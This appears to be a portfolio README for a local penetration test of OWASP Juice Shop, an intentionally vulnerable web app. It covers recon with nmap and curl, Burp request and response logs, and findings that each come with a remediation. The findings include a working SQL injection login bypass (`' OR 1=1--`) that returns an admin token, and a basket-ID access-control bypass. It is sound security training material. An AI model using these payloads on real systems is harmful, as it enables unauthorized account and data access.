# Web Application Penetration Testing Lab

A hands-on security assessment of OWASP Juice Shop, an intentionally vulnerable web app, run in a local lab.
**Disclaimer:** Authorized local lab testing only (`127.0.0.1:3000`). No other production or third-party targets were tested.

### OWASP Juice Shop Homepage

![OWASP Juice Shop](screenshots/01_juice_shop_homepage.png)

## Repository Structure

```tree
web-application-penetration-testing/
│
├── findings/
│   ├── F01-sql-injection-login.md
│   ├── F02-dom-xss-search.md
│   ├── F03-broken-access-control.md
│   ├── F04-exposed-files.md
│   └── F05-weak-login-protection.md
│
├── reports/
│   └── zap-report.html
│
├── screenshots/
│
└── README.md
```

## Objectives

- Map a web application's attack surface
- Find and verify vulnerabilities with automated and manual testing
- Report findings with severity and remediation

## Lab Architecture

| Tool | Version | Used for |
|---|---|---|
| Kali Linux | v2026.4 | Testing platform |
| Burp Suite Community | v2026.11.2 | Proxy and manual testing |
| ZAP | v2.17.1 | Crawling and scanning |
| Docker | v28.5.2+dfsg4 | Container |
| OWASP Juice Shop | v20.5.0 | Target |

## Table Of Contents

Scope > Reconnaissance > Mapping > Scanning > Manual Verification > Reports > Findings Summary > Conclusion

## Scope

- **Target:** OWASP Juice Shop (Docker, local loopback)
- **Attack Box:** Kali Linux
- **Tools:** OWASP ZAP (automated discovery/reporting), Burp Suite (manual verification)
- **Out of Scope:** External networks, host OS outside container

## Reconnaissance

```bash
nmap -sV -p 3000 127.0.0.1
curl -I http://127.0.0.1:3000
curl http://127.0.0.1:3000/robots.txt
```

### Mapping OWASP Juice Shop Using Burp Suite

- Configure Firefox proxy to `127.0.0.1:8080` and scope strictly to `http://127.0.0.1:3000`.
- On Burp Suite, turn intercept off under `Proxy > Intercept`, followed by adding OWASP Juice Shop to scope under `Target > Site map` and access `http://127.0.0.1:3000` via Firefox. The three examples below are journals for `/rest/products/search?q=`, `/rest/user/login` and `/rest/basket/{id}`

1. **Endpoint History Under /rest/products/search?q=**

```tree
GET /rest/products/search?q= HTTP/1.1
Host: 127.0.0.1:3000
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: application/json, text/plain, */*
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Referer: http://127.0.0.1:3000/
Connection: keep-alive
Cookie: language=en; welcomebanner_status=dismiss; cookieconsent_status=dismiss
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
If-None-Match: W/"6953-TxgFKk198y1gfdXvUyPq0/KFBE4"
Priority: u=0
```
![Endpoint History Under Search](screenshots/02_burp_search_endpoint_history.png)

2. **Endpoint History Under /rest/user/login**

```tree
POST /rest/user/login HTTP/1.1
Host: 127.0.0.1:3000
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: application/json, text/plain, */*
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Referer: http://127.0.0.1:3000/
Content-Type: application/json
Content-Length: 49
Origin: http://127.0.0.1:3000
Connection: keep-alive
Cookie: language=en; welcomebanner_status=dismiss; cookieconsent_status=dismiss
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Priority: u=0

{"email":"example@example.com","password":"1234"}
```
![Endpoint History Under Login](screenshots/03_burp_login_endpoint_history.png)

3. **Endpoint History Under /rest/basket/{id}**

```tree
GET /rest/basket/1 HTTP/1.1
Host: 127.0.0.1:3000
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: application/json, text/plain, */*
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Referer: http://127.0.0.1:3000/
Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoxLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiYWRtaW5AanVpY2Utc2gub3AiLCJwYXNzd29yZCI6IjAxOTIwMjNhN2JiZDczMjUwNTE2ZjA2OWRmMThiNTAwIiwicm9sZSI6ImFkbWluIiwiZGVsdXhlVG9rZW4iOiIiLCJsYXN0TG9naW5JcCI6IiIsInByb2ZpbGVJbWFnZSI6ImFzc2V0cy9wdWJsaWMvaW1hZ2VzL3VwbG9hZHMvZGVmYXVsdEFkbWluLnBuZyIsInRvdHBTZWNyZXQiOiIiLCJpc0FjdGl2ZSI6dHJ1ZSwiY3JlYXRlZEF0IjoiMjAyNi0xMi0zMCAxNTozOToyMS40OTkgKzAwOjAwIiwidXBkYXRlZEF0IjoiMjAyNi0xMi0zMCAxNTozOToyMS40OTkgKzAwOjAwIiwiZGVsZXRlZEF0IjpudWxsfSwiYmlkIjoxLCJpYXQiOjE3OTg2NDk3MzZ9.LT1xCnyoMpUvohRi-CzsnNrWy9XlRPV2ZDd_1GLByzdWaIBYz2CKCUvrBGxsdWm--vQQLOC6rcQ1hYZS0PdxpldbnOV67W0VOiumYqzWs-QlsrcT_ksVYwqhxw_buc2MfqpunvHdNQkVi1Fu7m--1KaGobti5fXzSQlMUSZLCDo
Connection: keep-alive
Cookie: language=en; welcomebanner_status=dismiss; cookieconsent_status=dismiss; token=eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoxLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiYWRtaW5AanVpY2Utc2gub3AiLCJwYXNzd29yZCI6IjAxOTIwMjNhN2JiZDczMjUwNTE2ZjA2OWRmMThiNTAwIiwicm9sZSI6ImFkbWluIiwiZGVsdXhlVG9rZW4iOiIiLCJsYXN0TG9naW5JcCI6IiIsInByb2ZpbGVJbWFnZSI6ImFzc2V0cy9wdWJsaWMvaW1hZ2VzL3VwbG9hZHMvZGVmYXVsdEFkbWluLnBuZyIsInRvdHBTZWNyZXQiOiIiLCJpc0FjdGl2ZSI6dHJ1ZSwiY3JlYXRlZEF0IjoiMjAyNi0xMi0zMCAxNTozOToyMS40OTkgKzAwOjAwIiwidXBkYXRlZEF0IjoiMjAyNi0xMi0zMCAxNTozOToyMS40OTkgKzAwOjAwIiwiZGVsZXRlZEF0IjpudWxsfSwiYmlkIjoxLCJpYXQiOjE3OTg2NDk3MzZ9.LT1xCnyoMpUvohRi-CzsnNrWy9XlRPV2ZDd_1GLByzdWaIBYz2CKCUvrBGxsdWm--vQQLOC6rcQ1hYZS0PdxpldbnOV67W0VOiumYqzWs-QlsrcT_ksVYwqhxw_buc2MfqpunvHdNQkVi1Fu7m--1KaGobti5fXzSQlMUSZLCDo; continueCode=7eVQXVyzQMBJwlgxW1eP4KYj5Dd899h3EG8mNkrRE2p3vZO9qanbo67LwElD
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
If-None-Match: W/"7ca-PAaY8Iv5tNlDgl7nDDanxEPODHw"
Priority: u=0
```
![Endpoint History Under Basket](screenshots/04_burp_basket_endpoint_history.png)

##

### Scanning OWASP Juice Shop Using ZAP

1. **One Page Scan Of OWASP Juice Shop Using Active Scan Using ZAP**

![Manual Active Scan Using ZAP](screenshots/05_zap_manual_active_scan.png)

2. **Whole Scan Of OWASP Juice Shop Using Spider, AJAX Spider and Active Scan Using ZAP**

![Spider Scan Using ZAP](screenshots/06_zap_spider_scan.png)
![AJAX Spider Scan Using ZAP](screenshots/07_zap_ajax_spider_scan.png)
![Active Scan Using ZAP](screenshots/08_zap_active_scan.png)

##

### Manual Verification For OWASP Juice Shop Using Burp Suite

1. **SQL Injection (login)**

**Description:** The login endpoint chains user email input directly into an SQLite database query without sanitization, allowing attackers to manipulate the query database by simply entering `' OR 1=1--`  and any random string in the Password field.

**Endpoint:** `POST /rest/user/login`

**Remediation:** Replace dynamic string chain with parameterized queries or safe ORM methods via Sequelize.

![SQL Injection](screenshots/09_burp_sql_injection_login.png)

**Request**

```tree
POST /rest/user/login HTTP/1.1
Host: 127.0.0.1:3000
Content-Length: 47
sec-ch-ua-platform: "Linux"
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36
Accept: application/json, text/plain, */*
sec-ch-ua: "Chromium";v="157", "Not-A.Brand";v="99"
Content-Type: application/json
sec-ch-ua-mobile: ?0
Origin: http://127.0.0.1:3000
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: http://127.0.0.1:3000/
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Cookie: welcomebanner_status=dismiss; cookieconsent_status=dismiss; language=en; continueCode=PVgMZE4p6L8NXYxJwoQ2vqjnG7lSRRhbRt790Ka3O71brWD5yzRBemkPl9VX
Connection: keep-alive

{"email":"' OR 1=1--","password":"testExample"}
```


**Response**

```tree
HTTP/1.1 200 OK
Access-Control-Allow-Origin: *
X-Content-Type-Options: nosniff
X-Frame-Options: SAMEORIGIN
Permissions-Policy: payment=(self)
X-Recruiting: /#/jobs
Content-Type: application/json; charset=utf-8
Content-Length: 784
ETag: W/"310-lKFbeUdYIYoUX54fEoK5xrTfw8o"
Vary: Accept-Encoding
Date: Thu, 31 Dec 2026 16:05:22 GMT
Connection: keep-alive
Keep-Alive: timeout=5

{"authentication":{"token":"eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoxLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiYWRtaW5AanVpY2Utc2gub3AiLCJwYXNzd29yZCI6IjAxOTIwMjNhN2JiZDczMjUwNTE2ZjA2OWRmMThiNTAwIiwicm9sZSI6ImFkbWluIiwiZGVsdXhlVG9rZW4iOiIiLCJsYXN0TG9naW5JcCI6IiIsInByb2ZpbGVJbWFnZSI6ImFzc2V0cy9wdWJsaWMvaW1hZ2VzL3VwbG9hZHMvZGVmYXVsdEFkbWluLnBuZyIsInRvdHBTZWNyZXQiOiIiLCJpc0FjdGl2ZSI6dHJ1ZSwiY3JlYXRlZEF0IjoiMjAyNi0xMi0zMSAxMjoyMzo1Ny4wMDIgKzAwOjAwIiwidXBkYXRlZEF0IjoiMjAyNi0xMi0zMSAxMjoyMzo1Ny4wMDIgKzAwOjAwIiwiZGVsZXRlZEF0IjpudWxsfSwiYmlkIjoxLCJpYXQiOjE3OTg3MzMxMjJ9.nZfCXbP_2-ZwrV3VPJDQR3hxXE00oKSA8g6fXhE_Jn8Zw5GiZyuJaSjLN06D_B3R7acpBOmK2GHp4gMJe2iKqsbPIiWEeSz9854mRA04HYnsWzNFujEOqgqu6SqzTg_w9RKrW5BPUARbivFijodwOQHpWGbCRO8MVZwVhOQnr-Y","bid":1,"umail":"admin@juice-sh.op"}}
```
![SQL Injection History](screenshots/10_burp_sql_injection_histroy.png)

##

2. **DOM XSS (search)**

**Description:** The search bar takes the q query parameter from the URL fragment and bypasses Angular's built-in DOM sanitization, causing an alert box to appear in the browser.

**Endpoint:** `/rest/products/search?q=`

**Remediation:** Remove bypassSecurityTrustHtml() from the search component and rely on Angular's default contextual output encoding.

![DOM XSS](screenshots/11_dom_xss.png)

**Request**

```tree
GET /rest/products/search?q= HTTP/1.1
Host: 127.0.0.1:3000
sec-ch-ua-platform: "Linux"
Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoxLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiYWRtaW5AanVpY2Utc2gub3AiLCJwYXNzd29yZCI6IjAxOTIwMjNhN2JiZDczMjUwNTE2ZjA2OWRmMThiNTAwIiwicm9sZSI6ImFkbWluIiwiZGVsdXhlVG9rZW4iOiIiLCJsYXN0TG9naW5JcCI6IiIsInByb2ZpbGVJbWFnZSI6ImFzc2V0cy9wdWJsaWMvaW1hZ2VzL3VwbG9hZHMvZGVmYXVsdEFkbWluLnBuZyIsInRvdHBTZWNyZXQiOiIiLCJpc0FjdGl2ZSI6dHJ1ZSwiY3JlYXRlZEF0IjoiMjAyNi0xMi0zMSAxMjoyMzo1Ny4wMDIgKzAwOjAwIiwidXBkYXRlZEF0IjoiMjAyNi0xMi0zMSAxMjoyMzo1Ny4wMDIgKzAwOjAwIiwiZGVsZXRlZEF0IjpudWxsfSwiYmlkIjoxLCJpYXQiOjE3OTg3MzMxMjJ9.nZfCXbP_2-ZwrV3VPJDQR3hxXE00oKSA8g6fXhE_Jn8Zw5GiZyuJaSjLN06D_B3R7acpBOmK2GHp4gMJe2iKqsbPIiWEeSz9854mRA04HYnsWzNFujEOqgqu6SqzTg_w9RKrW5BPUARbivFijodwOQHpWGbCRO8MVZwVhOQnr-Y
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36
Accept: application/json, text/plain, */*
sec-ch-ua: "Chromium";v="157", "Not-A.Brand";v="99"
sec-ch-ua-mobile: ?0
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: http://127.0.0.1:3000/
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Cookie: welcomebanner_status=dismiss; cookieconsent_status=dismiss; language=en; continueCode=PVgMZE4p6L8NXYxJwoQ2vqjnG7lSRRhbRt790Ka3O71brWD5yzRBemkPl9VX; token=eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoxLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiYWRtaW5AanVpY2Utc2gub3AiLCJwYXNzd29yZCI6IjAxOTIwMjNhN2JiZDczMjUwNTE2ZjA2OWRmMThiNTAwIiwicm9sZSI6ImFkbWluIiwiZGVsdXhlVG9rZW4iOiIiLCJsYXN0TG9naW5JcCI6IiIsInByb2ZpbGVJbWFnZSI6ImFzc2V0cy9wdWJsaWMvaW1hZ2VzL3VwbG9hZHMvZGVmYXVsdEFkbWluLnBuZyIsInRvdHBTZWNyZXQiOiIiLCJpc0FjdGl2ZSI6dHJ1ZSwiY3JlYXRlZEF0IjoiMjAyNi0xMi0zMSAxMjoyMzo1Ny4wMDIgKzAwOjAwIiwidXBkYXRlZEF0IjoiMjAyNi0xMi0zMSAxMjoyMzo1Ny4wMDIgKzAwOjAwIiwiZGVsZXRlZEF0IjpudWxsfSwiYmlkIjoxLCJpYXQiOjE3OTg3MzMxMjJ9.nZfCXbP_2-ZwrV3VPJDQR3hxXE00oKSA8g6fXhE_Jn8Zw5GiZyuJaSjLN06D_B3R7acpBOmK2GHp4gMJe2iKqsbPIiWEeSz9854mRA04HYnsWzNFujEOqgqu6SqzTg_w9RKrW5BPUARbivFijodwOQHpWGbCRO8MVZwVhOQnr-Y
If-None-Match: W/"6953-BKHGfD1cwLkNDHkabqx5UC/O0Qw"
Connection: keep-alive
```


**Response**

```tree
HTTP/1.1 304 Not Modified
Access-Control-Allow-Origin: *
X-Content-Type-Options: nosniff
X-Frame-Options: SAMEORIGIN
Permissions-Policy: payment=(self)
X-Recruiting: /#/jobs
ETag: W/"6953-BKHGfD1cwLkNDHkabqx5UC/O0Qw"
Date: Thu, 31 Dec 2026 16:05:22 GMT
Connection: keep-alive
Keep-Alive: timeout=5
```
![DOM XSS Search History](screenshots/12_burp_dom_xss_histroy.png)

##

3. **Broken Access Control**

**Description:** The application fails to enforce server-side role that checks on administrative routes and fails to verify resource ownership when retrieving user shopping baskets.

**Endpoint:** `GET /rest/basket/<id>`

**Remediation:** Enforce strict role-based access control middleware on all administrative endpoints and validate that the authenticated user's ID matches the requested resource owner.

**Request**

```tree
GET /rest/basket/2 HTTP/1.1
Host: 127.0.0.1:3000
sec-ch-ua-platform: "Linux"
Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoxLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiYWRtaW5AanVpY2Utc2gub3AiLCJwYXNzd29yZCI6IjAxOTIwMjNhN2JiZDczMjUwNTE2ZjA2OWRmMThiNTAwIiwicm9sZSI6ImFkbWluIiwiZGVsdXhlVG9rZW4iOiIiLCJsYXN0TG9naW5JcCI6IiIsInByb2ZpbGVJbWFnZSI6ImFzc2V0cy9wdWJsaWMvaW1hZ2VzL3VwbG9hZHMvZGVmYXVsdEFkbWluLnBuZyIsInRvdHBTZWNyZXQiOiIiLCJpc0FjdGl2ZSI6dHJ1ZSwiY3JlYXRlZEF0IjoiMjAyNi0xMi0zMSAxMjoyMzo1Ny4wMDIgKzAwOjAwIiwidXBkYXRlZEF0IjoiMjAyNi0xMi0zMSAxMjoyMzo1Ny4wMDIgKzAwOjAwIiwiZGVsZXRlZEF0IjpudWxsfSwiYmlkIjoxLCJpYXQiOjE3OTg3MzMxMjJ9.nZfCXbP_2-ZwrV3VPJDQR3hxXE00oKSA8g6fXhE_Jn8Zw5GiZyuJaSjLN06D_B3R7acpBOmK2GHp4gMJe2iKqsbPIiWEeSz9854mRA04HYnsWzNFujEOqgqu6SqzTg_w9RKrW5BPUARbivFijodwOQHpWGbCRO8MVZwVhOQnr-Y
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36
Accept: application/json, text/plain, */*
sec-ch-ua: "Chromium";v="157", "Not-A.Brand";v="99"
sec-ch-ua-mobile: ?0
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: http://127.0.0.1:3000/
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Cookie: welcomebanner_status=dismiss; cookieconsent_status=dismiss; language=en; token=eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoxLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiYWRtaW5AanVpY2Utc2gub3AiLCJwYXNzd29yZCI6IjAxOTIwMjNhN2JiZDczMjUwNTE2ZjA2OWRmMThiNTAwIiwicm9sZSI6ImFkbWluIiwiZGVsdXhlVG9rZW4iOiIiLCJsYXN0TG9naW5JcCI6IiIsInByb2ZpbGVJbWFnZSI6ImFzc2V0cy9wdWJsaWMvaW1hZ2VzL3VwbG9hZHMvZGVmYXVsdEFkbWluLnBuZyIsInRvdHBTZWNyZXQiOiIiLCJpc0FjdGl2ZSI6dHJ1ZSwiY3JlYXRlZEF0IjoiMjAyNi0xMi0zMSAxMjoyMzo1Ny4wMDIgKzAwOjAwIiwidXBkYXRlZEF0IjoiMjAyNi0xMi0zMSAxMjoyMzo1Ny4wMDIgKzAwOjAwIiwiZGVsZXRlZEF0IjpudWxsfSwiYmlkIjoxLCJpYXQiOjE3OTg3MzMxMjJ9.nZfCXbP_2-ZwrV3VPJDQR3hxXE00oKSA8g6fXhE_Jn8Zw5GiZyuJaSjLN06D_B3R7acpBOmK2GHp4gMJe2iKqsbPIiWEeSz9854mRA04HYnsWzNFujEOqgqu6SqzTg_w9RKrW5BPUARbivFijodwOQHpWGbCRO8MVZwVhOQnr-Y; continueCode=naYvZLPrBgEDx4Mb15pl2kOdRMIDSKKh2xTe4A3yNe86zJ79wqmRjWnXVKQo
If-None-Match: W/"a25-4eSTJe7GX8wiDcMrK+OtCBmywls"
Connection: keep-alive
```


**Response**

```tree
HTTP/1.1 200 OK
Access-Control-Allow-Origin: *
X-Content-Type-Options: nosniff
X-Frame-Options: SAMEORIGIN
Permissions-Policy: payment=(self)
X-Recruiting: /#/jobs
Content-Type: application/json; charset=utf-8
Content-Length: 793
ETag: W/"319-Bxs5KP6qx4YbTk1FvdO2DE5voi8"
Vary: Accept-Encoding
Date: Thu, 31 Dec 2026 17:41:23 GMT
Connection: keep-alive
Keep-Alive: timeout=5

{"status":"success","data":{"id":2,"coupon":null,"UserId":2,"createdAt":"2026-12-31T12:24:04.045Z","updatedAt":"2026-12-31T12:24:04.045Z","Products":[{"id":4,"name":"Raspberry Juice (1000ml)","description":"Made from blended Raspberry Pi, water and sugar.","price":4.99,"deluxePrice":4.99,"image":"raspberry_juice.jpg","alternateImages":[{"file":"raspberry_juice-1x.avif","format":"image/avif","density":"1x"},{"file":"raspberry_juice-2x.avif","format":"image/avif","density":"2x"},{"file":"raspberry_juice-3x.avif","format":"image/avif","density":"3x"}],"createdAt":"2026-12-31T12:24:01.331Z","updatedAt":"2026-12-31T12:24:01.331Z","deletedAt":null,"BasketItem":{"ProductId":4,"BasketId":2,"id":4,"quantity":2,"createdAt":"2026-12-31T12:24:04.736Z","updatedAt":"2026-12-31T12:24:04.736Z"}}]}}
```
![Broken Access Control History](screenshots/13_burp_broken_access_control_histroy.png)

##

4. **Exposed Files (/ftp)**

**Description:** The web server exposes an unauthenticated /ftp directory listing containing sensitive internal documents, backup files, and configuration metadata.

**Endpoint:** `GET /ftp` `(e.g., /ftp/acquisitions.md, /ftp/package.json.bak)`

**Remediation:** Remove sensitive and backup files from public web directories, disable directory indexing, and require authentication for file download endpoints.

**Request**

```tree
GET /ftp HTTP/1.1
Host: 127.0.0.1:3000
sec-ch-ua: "Chromium";v="157", "Not-A.Brand";v="99"
sec-ch-ua-mobile: ?0
sec-ch-ua-platform: "Linux"
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: none
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Cookie: welcomebanner_status=dismiss; cookieconsent_status=dismiss; language=en; token=eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoxLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiYWRtaW5AanVpY2Utc2gub3AiLCJwYXNzd29yZCI6IjAxOTIwMjNhN2JiZDczMjUwNTE2ZjA2OWRmMThiNTAwIiwicm9sZSI6ImFkbWluIiwiZGVsdXhlVG9rZW4iOiIiLCJsYXN0TG9naW5JcCI6IiIsInByb2ZpbGVJbWFnZSI6ImFzc2V0cy9wdWJsaWMvaW1hZ2VzL3VwbG9hZHMvZGVmYXVsdEFkbWluLnBuZyIsInRvdHBTZWNyZXQiOiIiLCJpc0FjdGl2ZSI6dHJ1ZSwiY3JlYXRlZEF0IjoiMjAyNi0xMi0zMSAxMjoyMzo1Ny4wMDIgKzAwOjAwIiwidXBkYXRlZEF0IjoiMjAyNi0xMi0zMSAxMjoyMzo1Ny4wMDIgKzAwOjAwIiwiZGVsZXRlZEF0IjpudWxsfSwiYmlkIjoxLCJpYXQiOjE3OTg3MzMxMjJ9.nZfCXbP_2-ZwrV3VPJDQR3hxXE00oKSA8g6fXhE_Jn8Zw5GiZyuJaSjLN06D_B3R7acpBOmK2GHp4gMJe2iKqsbPIiWEeSz9854mRA04HYnsWzNFujEOqgqu6SqzTg_w9RKrW5BPUARbivFijodwOQHpWGbCRO8MVZwVhOQnr-Y; continueCode=naYvZLPrBgEDx4Mb15pl2kOdRMIDSKKh2xTe4A3yNe86zJ79wqmRjWnXVKQo
Connection: keep-alive
```


**Response**

```tree
HTTP/1.1 200 OK
Access-Control-Allow-Origin: *
X-Content-Type-Options: nosniff
X-Frame-Options: SAMEORIGIN
Permissions-Policy: payment=(self)
X-Recruiting: /#/jobs
Content-Type: text/html; charset=utf-8
Vary: Accept-Encoding
Date: Thu, 31 Dec 2026 18:00:17 GMT
Connection: keep-alive
Keep-Alive: timeout=5
Content-Length: 11323

<html>
.
    .
        .
    .
.
</html>
```
![Exposed Files](screenshots/14_burp_exposed_files.png)
![Exposed Files History](screenshots/15_burp_exposed_files_history.png)

##

5. **Weak Login Protection**

**Description:** The authentication endpoint lacks rate limiting, account and lockout mechanisms, while allowing accounts to use weak, easily guessable passwords.

**Endpoint:** `POST /rest/user/login`

**Remediation:** Implement rate limiting (e.g., express-rate-limit), progressive delays or temporary account lockouts after repeated failed logins, and enforce strong password policies.

**Request**

```tree
POST /rest/user/login HTTP/1.1
Host: 127.0.0.1:3000
Content-Length: 34
sec-ch-ua-platform: "Linux"
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36
Accept: application/json, text/plain, */*
sec-ch-ua: "Chromium";v="157", "Not-A.Brand";v="99"
Content-Type: application/json
sec-ch-ua-mobile: ?0
Origin: http://127.0.0.1:3000
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: http://127.0.0.1:3000/
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Cookie: welcomebanner_status=dismiss; cookieconsent_status=dismiss; language=en; continueCode=naYvZLPrBgEDx4Mb15pl2kOdRMIDSKKh2xTe4A3yNe86zJ79wqmRjWnXVKQo
Connection: keep-alive

{"email":"test","password":"test"}
```


**Response**

```tree
HTTP/1.1 401 Unauthorized
Access-Control-Allow-Origin: *
X-Content-Type-Options: nosniff
X-Frame-Options: SAMEORIGIN
Permissions-Policy: payment=(self)
X-Recruiting: /#/jobs
Content-Type: text/html; charset=utf-8
Content-Length: 26
ETag: W/"1a-ARJvVK+smzAF3QQve2mDSG+3Eus"
Vary: Accept-Encoding
Date: Thu, 31 Dec 2026 18:12:03 GMT
Connection: keep-alive
Keep-Alive: timeout=5

Invalid email or password.
```
![Weak Login Protection History](screenshots/16_burp_weak_login_protection_history.png)

##

## Reports

- [ZAP Scan Report](reports/zap-report.html): Assessment results and raw scan output.
- [Detailed Findings](findings/): Steps to reproduce, impact and fix for each issue.

## Findings Summary

| ID | Finding | Severity | Status |
|---|---|---|---|
| F01 | SQL injection (login) | Critical | Open / Exploitable |
| F02 | DOM-based XSS (search) | Medium to High | Open / Exploitable |
| F03 | Broken Access Control | High | Open / Exploitable |
| F04 | Exposed files (/ftp) | Medium to High | Open / Exploitable |
| F05 | Weak Login Protection | Medium | Open / Exploitable |

## Conclusion

- JavaScript-heavy apps need browser-based crawling, such as ZAP's AJAX Spider, to map them properly.
- Access control has to be enforced on the server, because anyone can change a request in Burp Repeater.
- Input handling flaws like SQL injection and XSS are prevented through parameterized queries, output encoding and safe DOM methods.
